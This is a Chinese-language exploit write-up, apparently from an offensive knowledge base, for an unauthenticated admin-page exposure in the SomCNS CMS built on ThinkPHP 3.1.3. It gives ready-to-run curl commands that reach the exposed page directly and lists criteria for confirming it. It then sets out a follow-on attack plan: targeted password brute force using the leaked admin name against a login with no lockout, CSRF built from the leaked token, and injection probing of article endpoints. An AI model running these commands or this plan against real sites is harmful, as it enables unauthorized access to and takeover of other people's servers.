# SomCNS / ThinkPHP 3.1.3 后台 /Admin/Public/cpanel 零鉴权直出管理后台主页

## 1. 指纹与前置

- 产品：SomCNS「商机互联云享天下网站管理系统」，站群 CMS，框架 ThinkPHP 3.1.3
- 后台路由形如 `/Admin/<Controller>/<action>` 与 `/admin/<controller>/<action>.html`
- 后台表单普遍带隐藏域 `__hash__`（CSRF token，形如 `<32hex>_<32hex>`）
- 页面 `content-type: text/html; charset=gbk`
- 鉴权集中实现于 `CommonAction::_initialize`（非白名单 Host 一律 302 → `/Admin/Index/login`）
- **Admin 组的 Public 控制器（cpanel / left / top）不参与该鉴权**，属后台框架页

无需任何账号、Cookie、Token。

## 2. 复现（一键）

```bash
T=<TARGET_DOMAIN>; IP=<ORIGIN_IP>

# 关键点：--noproxy '*' 直连源站 + --resolve 钉住授权 IP
# 否则本机代理/fake-ip 会返回代理页，造成假 200
curl -sk --noproxy '*' --resolve $T:443:$IP \
     -H 'Cookie:' -D - \
     "https://$T/Admin/Public/cpanel" \
     -o cp.bin -w '%{http_code} %{size_download}\n'
```

期望：

```
HTTP/2 200
content-type: text/html; charset=gbk
set-cookie: PHPSESSID=<每次请求生成的新值>
11185
```

GBK 正文转码查看：

```bash
iconv -f gbk -t utf-8 cp.bin | grep -nE '您好|IP：端口|PHP版本|MySQL|__hash__|editArticle'
```

## 3. 判据（四条同时满足才算成立）

1. HTTP 200，体积约 11.2KB（实测 11185~11195B），`charset=gbk`。
2. 正文出现 `您好，<span ...><管理员显示名></span>` —— 后台首页问候语。
3. 正文出现服务器环境块：`主机名 (IP：端口)`（如 `(127.0.0.1:80)`）、`Web服务器`、`PHP版本`、`MySQL 版本`。
4. 正文出现文章管理列表：`value="<id>"`、文章标题、发布时间、`/admin/article/editArticle/aid/<id>.html` 修改链接，以及 `doDelArticle` / `doSaveOrder` / `addArticle` 等操作端点；并含隐藏域 `__hash__`。

## 4. 证明「真的实时渲染 + 真的零鉴权」

```bash
# 4.1 随机 query 被回显 ⇒ 应用实时渲染，不是冻结快照/静态缓存
curl -sk --noproxy '*' --resolve $T:443:$IP -H 'Cookie:' \
     "https://$T/Admin/Public/cpanel?t=1621001" -D - -o cp2.bin
# 期望 200 / 11195B，HTML 里 canonical="https://$T/Admin/Public/cpanel?t=1621001"

# 4.2 伪造会话仍出同一内容 ⇒ 内容不依赖登录态
curl -sk --noproxy '*' --resolve $T:443:$IP \
     -H 'Cookie: PHPSESSID=aaaaaaaaaaaaaaaaaaaaaaaaaa' \
     "https://$T/Admin/Public/cpanel?t=1624001" -D - -o cp3.bin
# 期望 200 / 11195B，set-cookie 原样回显伪 PHPSESSID，正文仍是同一个管理员名与同一文章列表
```

## 5. 阴性对照（界定缺陷范围，避免误报「后台全开放」）

```bash
# 同控制器其它动作：多为 302/0B
curl -sk --noproxy '*' --resolve $T:443:$IP "https://$T/Admin/Public/main?t=162301" -o /dev/null -w '%{http_code} %{size_download}\n'

# 其它后台控制器：200 但返回 9277~9313B 登录表单
curl -sk --noproxy '*' --resolve $T:443:$IP "https://$T/Admin/Member/listMember.html?t=1622002" -o m.bin -w '%{http_code} %{size_download}\n'
iconv -f gbk -t utf-8 m.bin | grep -c '<form id="Login"'
```

- `/Admin/Public/main` → 302 / 0B
- `/Admin/Member/listMember.html` → 200 / 约 9.3KB，含 `<form id="Login">`
- 另测 Member / Config / Backup / Article / Qrcode / Update / Wap / Message / editArticle 带 query 一律 9277~9313B 登录表单

结论：缺口仅存在于 `Admin/Public` 控制器的部分动作（cpanel / left / top），不是整站无鉴权。

## 6. 取到的情报与后续利用

| 泄露项 | 复用价值 |
|---|---|
| 管理员显示名（如 `tianyuan`） | 确定性用户名；此前盲猜用户名的 2.2 万次口令尝试可直接改为定向爆破（配合后台登录无验证码、无失败锁定/频控，见 KB `somcns-thinkphp3.1.3-admin-login-no-captcha-no-lockout-brute`） |
| `__hash__`（与请求 URI 绑定） | 构造后台表单 CSRF；结合已知写点（addArticle / doSaveOrder）评估状态变更 |
| 文章数据库 ID + `/admin/article/editArticle/aid/<id>.html` | 后台文章写点/注入点入口清单，可逐个做鉴权与注入探测 |
| 服务器环境 `(127.0.0.1:80)`、Apache、php-cgi、PHP 5.4.45、mysqlnd 5.0.10 | 内网拓扑线索 + 老旧组件面（PHP 5.4 EOL，配合 php-cgi/FastCGI 议题评估） |
| 每次响应新 PHPSESSID | 说明会话与页面渲染解耦，可直接并发，无会话互相踩踏 |

## 7. 失败排查

| 现象 | 原因 |
|---|---|
| 200 但内容是代理商/调度页或证书错误页 | 未加 `--noproxy '*'`，或未 `--resolve` 钉源站 |
| 302 → `/Admin/Index/login` | 目标不是 SomCNS，或该动作名不在 Public 白名单内（版本差异） |
| 404 | 路由不同（尝试 `/index.php?s=/Admin/Public/cpanel` 或 `/admin/public/cpanel.html` 等 pathinfo 形态） |
| 200 但 9.x KB 且含 `<form id="Login">` | 打到了非 Public 控制器，属正常鉴权行为，不是漏洞 |
| 正文乱码 | 未 `iconv -f gbk -t utf-8` |

## 8. 关联条目

- `thinkphp3.1.3-somcns-admin-public-left-top-zero-auth-menu-ha` — 同控制器 `/Admin/Public/left|top` 零鉴权直出后台菜单与后台控制器字典
- `somcns-thinkphp3.1.3-admin-login-no-captcha-no-lockout-brute` — 后台登录无验证码/无锁定，可承接本条目泄露的用户名做定向爆破
- `thinkphp3.1.3-pathinfo-静态模板路径当控制器-无法加载模块-调试异常页泄版本与绝对路径` — 同站调试模式泄版本与绝对路径